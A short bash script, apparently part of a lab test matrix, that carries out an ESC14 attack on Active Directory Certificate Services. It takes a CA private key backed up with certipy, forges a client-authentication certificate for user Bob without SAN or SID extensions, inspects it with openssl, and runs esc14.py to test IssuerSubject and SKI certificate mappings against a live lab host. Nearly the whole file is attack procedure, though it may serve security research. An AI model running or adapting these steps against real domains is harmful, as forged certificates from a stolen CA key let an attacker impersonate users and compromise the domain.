#!/bin/bash
# 30-587.sh - ESC14 on 587 with a forged ClientAuth certificate that has no SAN
# and no SID extension. Driver: esc14.py (corrected mapping strings).
set -u
export PATH=$HOME/.local/bin:$HOME/cep/bin:$PATH; unset KRB5CCNAME
D=10.0.0.10
say() { printf '\n[%s] ==== %s ====\n' "$(date +%H:%M:%S)" "$*"; }

say "0 CA key (from certipy ca -backup)"
ls -l LAB-CA01-CA.pfx 2>&1 | tee ca-key.txt

say "1 forge ClientAuth no-SAN leaf (subject Bob, no UPN, no SID extension)"
python3 forge_root_leaf.py LAB-CA01-CA.pfx bob-nosan --dn "CN=Bob,CN=Users,DC=lab,DC=local" 2>&1 | tee forge.txt

say "2 certificate shape"
openssl pkcs12 -in bob-nosan.pfx -passin pass: -nokeys -legacy 2>/dev/null \
  | openssl x509 -noout -subject -issuer -serial 2>&1 | tee shape.txt
openssl pkcs12 -in bob-nosan.pfx -passin pass: -nokeys -legacy 2>/dev/null \
  | openssl x509 -noout -text 2>/dev/null | sed -n '/X509v3 extensions/,/Signature Algorithm/p' | tee -a shape.txt

say "3 mapping strings"
python3 esc14.py bob-nosan.pfx --print 2>&1 | tee strings.txt

say "4 live matrix on 587: IssuerSubject both DN orders, SKI control"
python3 esc14.py bob-nosan.pfx issuersubject issuersubject_certutil ski 2>&1 | tee matrix-587.txt

echo "RESULT: ROW30_587_DONE"
